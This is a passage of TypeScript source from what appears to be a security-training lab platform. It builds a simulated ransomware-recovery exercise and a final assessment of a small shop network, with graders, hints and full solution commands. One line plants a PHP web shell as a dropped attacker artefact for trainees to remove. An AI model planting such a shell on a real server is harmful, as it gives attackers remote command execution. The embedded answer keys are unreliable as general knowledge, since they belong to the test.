      { time: incident + 60 * 60000 + rng.int(0, 30) * 60000, host: 'web01', paths: ['/var/www'], files: { ...enc(version(3)), '/var/www/html/README_RESTORE_FILES.txt': 'Your files are encrypted. Pay 2 BTC.\n' } },
    ];
    seedRepo(bkp.sys!, '/srv/restic/web01', pw, snaps);
    for (const [k, v] of Object.entries(enc(version(3)))) fileAt(ws, k, v);
    fileAt(ws, '/var/www/html/README_RESTORE_FILES.txt', 'Your files are encrypted. Pay 2 BTC.\n');
    if (hard(mode)) fileAt(ws, '/var/www/html/.svc.php', '<?php system($_GET["x"]); ?>\n');
    const good = snaps[2];
    const goodId = hex(sha256(`${hex(sha256(`repo:/srv/restic/web01:${pw}`)).slice(0, 10)}:${good.time}:/var/www`)).slice(0, 8);
    const rpoH = Math.floor((incident - good.time) / 3600000);
    const tasks: Task[] = [
      { id: 'restore', text: 'The web content on WEB01 is restored to the last clean version (every file matches the last pre-incident snapshot).', explain: 'Pick the right snapshot.', check: ({ topo }) => {
          const ss = sysIn(topo, 'web');
          for (const [k, v] of Object.entries(good.files)) if (ss.fs[k]?.c !== v) return failR(`${k} does not match the last clean snapshot${(ss.fs[k]?.c ?? '').includes('ENCRYPTED') ? ' (still encrypted – was the latest snapshot restored?)' : ''}.`);
          return pass('Content restored.');
        } },
      { id: 'clean', text: `Attacker artefacts are removed from /var/www/html (ransom note${hard(mode) ? ' and any dropped web shell' : ''}).`, explain: 'restore does not delete extra files.', check: ({ topo }) => {
          const extra = Object.keys(sysIn(topo, 'web').fs).filter((k) => k.startsWith('/var/www/html/') && !(k in good.files));
          return extra.length ? failR(`Still present: ${extra.join(', ')}.`) : pass('Artefacts removed.');
        } },
      { id: 'q1', text: 'Answer: the ID (first 8 characters) of the snapshot you restored.', explain: 'restic snapshots.', check: ({ answers }) => answerEq(answers, 'q1', goodId, 'Snapshot ID', (x) => x.trim().slice(0, 8).toLowerCase()) },
      { id: 'q2', text: 'Answer: achieved RPO – how many full hours of changes were lost (incident time minus the time of the restored snapshot, rounded down)?', explain: 'The ransom note timestamp marks the incident.', check: ({ answers }) => answerEq(answers, 'q2', rpoH, 'Hours') },
      { id: 'q3', text: 'Answer: why not restore the newest snapshot?', explain: 'It was taken after the encryption.', check: ({ answers }) => pickAnswer(answers, 'q3', 'It was taken after the files were encrypted') },
    ];
    const R = 'rest:http://BKP01:8000/web01';
    const cmds = [`sudo restic -r ${R} --password-file /root/.restic-pass snapshots`, `sudo restic -r ${R} --password-file /root/.restic-pass restore ${goodId} --target /`, 'sudo rm /var/www/html/README_RESTORE_FILES.txt', ...(hard(mode) ? ['sudo rm /var/www/html/.svc.php'] : [])];
    return {
      seed,
      brief: `Ransomware hit WEB01 overnight. The incident timeline (from the EDR) puts the encryption at ${fmtUtc(incident)}. The local backup repository was wiped, but WEB01 also backs up nightly – plus an extra run this morning – to the append-only repository ${R} (password in /root/.restic-pass, which survived). Restore the site from the right snapshot, clean up, and report the achieved RPO.${hard(mode) ? ' Assume the attacker may have left more than a ransom note.' : ''}`,
      summary: goodId,
      topology: t,
      tasks,
      answers: [{ id: 'q1', label: 'Snapshot ID restored' }, { id: 'q2', label: 'Hours of data lost' }, { id: 'q3', label: 'Why not the newest?', options: ['It was taken after the files were encrypted', 'It is too large', 'Append-only repositories cannot restore the newest snapshot', 'It belongs to another host'] }],
      examMinutes: 25,
      guided: [
        { title: 'List snapshots', device: 'WEB01', cmd: cmds[0], body: `Compare times with the incident (${fmtUtc(incident)}).` },
        { title: 'Inspect before restoring', device: 'WEB01', cmd: `sudo restic -r ${R} --password-file /root/.restic-pass ls latest`, body: 'The newest one contains a ransom note – it was taken after the encryption.' },
        { title: 'Restore', device: 'WEB01', cmd: `sudo restic -r ${R} --password-file /root/.restic-pass restore ID --target /`, body: 'Paths are restored to their original location.' },
        { title: 'Clean and verify', device: 'WEB01', cmd: 'ls -la /var/www/html', body: 'Remove the ransom note' + (hard(mode) ? ' and hidden files' : '') + '; cat the files.' },
      ],
      hints: ['Last snapshot BEFORE the incident.', 'restic snapshots / ls / restore --target /', `The clean snapshot is ${goodId} (${fmtUtc(good.time)}).`, 'rm what is not part of the site; RPO = incident − snapshot time.', `${cmds.join('\n')}\nRPO: ${rpoH} h`],
      solution: `${cmds.join('\n')}\nRestored ${goodId}; RPO ${rpoH} h.`,
      solve(t) {
        t = sh(t, 'web', cmds);
        return { topo: t, answers: { q1: goodId, q2: String(rpoH), q3: 'It was taken after the files were encrypted' }, events: [] };
      },
    };
  },
};

// ------------------------------------------------------------------ SEC-020
export const SEC020: FunctionalLab = {
  meta: labById('SEC-020')!,
  canonicalSeed: 420020,
  concept: `A security assessment ties everything together: inventory → find weaknesses (configuration, vulnerabilities, access, resilience) → prioritise → fix → verify → document residual risk.
Residual risk is what remains after treatment; it must be explicitly ACCEPTED by an owner (with compensating controls and a review date) – never silently ignored.
Use the tools from this module: iptables -L -n -v, vulnscan, openssl s_client, sudo -l -U, ls -l, restic snapshots.`,
  takeaways: ['Work through layers: network, host, access, resilience.', 'Verify each fix with evidence.', 'Residual risk is documented and accepted by an owner.'],
  related: ['SEC-005', 'SEC-012', 'SEC-018'],
  generate(seed, mode) {
    const rng = createRng(seed);
    const [lan] = nets(rng, 1);
    const wan = '192.0.2';
    const dom = rng.pick(['shop.example', 'store.example', 'market.example']);
    const host = `www.${dom}`;
    const t: Topology = { devices: [], links: [] };
    const fw = fwHost(t, 'FW1', rng, 'fw', [{ ip: `${lan}.1` }, { ip: `${wan}.1` }], { x: 420, y: 200 });
    sw(t, 'SW1', rng, 'sw', 240, 200);
    const web = linuxHost(t, 'WEB01', rng, 'web', { ip: `${lan}.80`, gw: `${lan}.1`, x: 60, y: 80 });
    const app = linuxHost(t, 'APP01', rng, 'app', { ip: `${lan}.20`, gw: `${lan}.1`, x: 60, y: 220, users: [{ name: 'student', groups: ['sudo', 'adm'] }, { name: 'intern', groups: ['sudo'] }] });
    const bkp = linuxHost(t, 'BKP01', rng, 'bkp', { ip: `${lan}.200`, gw: `${lan}.1`, x: 60, y: 360 });
    const inet = linuxHost(t, 'INTERNET', rng, 'inet', { ip: `${wan}.50`, gw: `${wan}.1`, x: 640, y: 200 });
    link(t, 'web', 'eth0', 'sw', fa(1));
    link(t, 'app', 'eth0', 'sw', fa(2));
    link(t, 'bkp', 'eth0', 'sw', fa(3));
    link(t, 'sw', G1, 'fw', 'eth0');
    link(t, 'inet', 'eth0', 'fw', 'eth1');
    iptRestore(fw.sys!, ['*filter', ':INPUT DROP [0:0]', ':FORWARD DROP [0:0]', ':OUTPUT ACCEPT [0:0]', `-A INPUT -s ${lan}.0/24 -i eth0 -p tcp --dport 22 -j ACCEPT`, '-A FORWARD -m conntrack --ctstate ESTABLISHED,RELATED -j ACCEPT', '-A FORWARD -i eth1 -j ACCEPT', '-A FORWARD -i eth0 -o eth1 -j ACCEPT', 'COMMIT'].join('\n'));
    // web: TLS with expired cert, vulnerable nginx
    const ws = web.sys!;
    pkg(ws, 'nginx', '1.18.0-6ubuntu14.3');
    addService(web, 'nginx', 80);
    const root = mkRoot('Shop Root CA', `${seed}`, ws.clock - 900 * DAY);
    const int = mkSub(root, 'Shop Issuing CA', `${seed}`, ws.clock - 800 * DAY);
    const leaf = mkLeaf(int, host, [host], `${seed}`, ws.clock - 400 * DAY, 365);
    dirAt(ws, '/root/ca', 0o700);
    fileAt(ws, '/root/ca/int.crt', pem(int.cert));
    fileAt(ws, '/root/ca/int.key', pem(int.key), 0o600);
    fileAt(ws, '/etc/ssl/private/shop.key', pem(leaf.key), 0o600);
    fileAt(ws, '/etc/ssl/certs/shop-fullchain.crt', pem(leaf.cert) + pem(int.cert));
    fileAt(ws, '/etc/nginx/sites-enabled/shop', `server {\n    listen 443 ssl;\n    server_name ${host};\n    ssl_certificate /etc/ssl/certs/shop-fullchain.crt;\n    ssl_certificate_key /etc/ssl/private/shop.key;\n}\n`);
    nginxLoad(ws);
    addService(web, 'nginx-tls', 443);
    const is = inet.sys!;
    fileAt(is, '/etc/ssl/certs/ca-certificates.crt', `# bundle\n${pem(root.cert)}`);
    fileAt(is, '/etc/hosts', `127.0.0.1 localhost\n${wan}.1 ${host}\n`);
    // FW1 publishes WEB01 at its outside address? keep routing simple: clients use the real address
    fileAt(is, '/etc/hosts', `127.0.0.1 localhost\n${lan}.80 ${host}\n`);
    // app: excess privilege, readable shadow, no backups
    const as = app.sys!;
    as.fs['/etc/shadow'].mode = 0o644;
    as.installed.push('restic');
    fileAt(as, '/srv/data/customers.db', 'customer records (simulated)\n', 0o640);
    fileAt(as, '/root/.restic-pass', 'Lattice-Ember-Quartz-2026\n', 0o600);
    restServer(bkp, true);
    dirAt(as, '/home/student/notes', 0o755, 'student', 'student');
    fileAt(as, '/home/student/notes/exceptions.txt', 'RISK ACCEPTANCE RA-07 (owner: Head of Operations, review 2027-03)\nThe label printer PRN-02 only supports SMBv1. Compensating control: isolated VLAN, no Internet access.\n', 0o644, 'student', 'student');
    const tasks: Task[] = [
      { id: 'fw', text: 'FW1: from the Internet only HTTPS to WEB01 is allowed (no HTTP, nothing to APP01 or BKP01); LAN → Internet still works.', explain: 'Remove the over-permissive rule, add a specific one.', check: ({ topo }) => flows(topo, [{ from: 'inet', ip: `${lan}.80`, port: 443, want: true, label: 'Internet → WEB01 HTTPS' }, { from: 'inet', ip: `${lan}.80`, port: 80, want: false, label: 'Internet → WEB01 HTTP' }, { from: 'inet', ip: `${lan}.20`, port: 22, want: false, label: 'Internet → APP01 SSH' }, { from: 'inet', ip: `${lan}.200`, port: 8000, want: false, label: 'Internet → BKP01' }, { from: 'app', ip: `${wan}.50`, port: 22, want: true, label: 'LAN → Internet' }]) },
      { id: 'web', text: `WEB01: https://${host} verifies from the Internet client and nginx is patched against CVE-2021-23017.`, explain: 'Renew the certificate; apt install --only-upgrade nginx.', check: ({ topo }) => {
          const r = tlsCheck(topo, 'inet', 'web', host);
          if (!r.ok) return failR(r.curlErr ?? 'TLS fails.');
          return VULNDB.filter((v) => reallyVulnerable(byId(topo, 'web')!, v)).length ? failR('nginx is still vulnerable.') : pass('Web tier fixed.');
        } },
      { id: 'app', text: 'APP01: the intern has no sudo rights and /etc/shadow is mode 640.', explain: 'gpasswd -d ; chmod.', check: ({ topo }) => {
          const ss = sysIn(topo, 'app');
          if (groupByName(ss, 'sudo')!.members.includes('intern')) return failR('intern is still a sudoer.');
          return modeOf(ss.fs['/etc/shadow']) === 0o640 ? pass('Access fixed.') : failR('/etc/shadow is not 640.');
        } },
      { id: 'backup', text: 'APP01: /srv/data is backed up to the immutable repository rest:http://BKP01:8000/app01 (password file /root/.restic-pass).', explain: 'restic init + backup.', check: ({ topo }) => (snapHas(repoSnapshots(sysIn(topo, 'bkp'), '/srv/restic/app01'), ['/srv/data']) ? pass('Customer data backed up off-host.') : failR('No snapshot of /srv/data on BKP01.')) },
      { id: 'q', text: 'Answer: which risk remains, formally accepted (see ~/notes/exceptions.txt on APP01)?', explain: 'RA-07.', check: ({ answers }) => pickAnswer(answers, 'q', 'SMBv1 on the label printer PRN-02') },
    ];
    const fwCmds = ['sudo iptables -D FORWARD -i eth1 -j ACCEPT', `sudo iptables -A FORWARD -i eth1 -o eth0 -d ${lan}.80 -p tcp --dport 443 -j ACCEPT`, 'sudo netfilter-persistent save'];
    const webCmds = [`sudo openssl req -new -key /etc/ssl/private/shop.key -subj "/CN=${host}" -addext "subjectAltName=DNS:${host}" -out /tmp/shop.csr`, 'sudo openssl x509 -req -in /tmp/shop.csr -CA /root/ca/int.crt -CAkey /root/ca/int.key -days 397 -copy_extensions copy -out /tmp/shop.crt', 'sudo cat /tmp/shop.crt /root/ca/int.crt | sudo tee /etc/ssl/certs/shop-fullchain.crt > /dev/null', 'sudo apt install --only-upgrade nginx', 'sudo nginx -t', 'sudo systemctl reload nginx'];
    const appCmds = ['sudo gpasswd -d intern sudo', 'sudo chmod 640 /etc/shadow', 'sudo restic -r rest:http://BKP01:8000/app01 --password-file /root/.restic-pass init', 'sudo restic -r rest:http://BKP01:8000/app01 --password-file /root/.restic-pass backup /srv/data'];
    void hard(mode);
    return {
      seed,
      brief: `Final assessment of a small online shop before an audit. FW1 (eth0 = LAN ${lan}.0/24, eth1 = Internet) protects WEB01 (https://${host}), APP01 (customer database in /srv/data) and BKP01 (append-only rest-server). Required state: only HTTPS from the Internet to WEB01; a valid certificate (intermediate CA material is in /root/ca on WEB01) and a patched web server; least privilege and protected password hashes on APP01; an off-host immutable backup of the customer data. Then identify the formally accepted residual risk.`,
      summary: dom,
      topology: t,
      tasks,
      answers: [{ id: 'q', label: 'Accepted residual risk', options: ['SMBv1 on the label printer PRN-02', 'Telnet on WEB01', 'Expired certificate', 'No backups of APP01'] }],
      examMinutes: 60,
      guided: [
        { title: 'Network', device: 'FW1', cmd: 'sudo iptables -L FORWARD -n -v --line-numbers', body: 'Which rule lets the whole Internet in?' },
        { title: 'Web', device: 'INTERNET', cmd: `curl https://${host}`, body: 'Then on WEB01: openssl x509 -noout -dates; apt list --upgradable.' },
        { title: 'Host access', device: 'APP01', cmd: 'getent group sudo ; ls -l /etc/shadow', body: 'Remove the intern; chmod 640.' },
        { title: 'Resilience', device: 'APP01', cmd: 'sudo restic -r rest:http://BKP01:8000/app01 --password-file /root/.restic-pass init', body: 'Then backup /srv/data and check snapshots.' },
      ],
      hints: ['Four areas: firewall, web (TLS + patch), host access, backups.', 'iptables -L -n -v ; curl https ; vulnscan/apt list --upgradable ; getent group sudo ; restic snapshots', 'The over-permissive rule is "-i eth1 -j ACCEPT".', 'iptables -D/-A ; openssl req/x509 ; apt install --only-upgrade nginx ; gpasswd -d ; restic init/backup', `FW1:\n${fwCmds.join('\n')}\nWEB01:\n${webCmds.join('\n')}\nAPP01:\n${appCmds.join('\n')}`],
      solution: `FW1:\n ${fwCmds.join('\n ')}\nWEB01:\n ${webCmds.join('\n ')}\nAPP01:\n ${appCmds.join('\n ')}\nAccepted: SMBv1 on PRN-02 (RA-07).`,
      solve(t) {
        t = sh(t, 'fw', fwCmds);
        t = sh(t, 'web', webCmds);
        t = sh(t, 'app', appCmds);
        return { topo: t, answers: { q: 'SMBv1 on the label printer PRN-02' }, events: [] };
      },
    };
  },
};
void keyIn;
export type { LinuxSys };
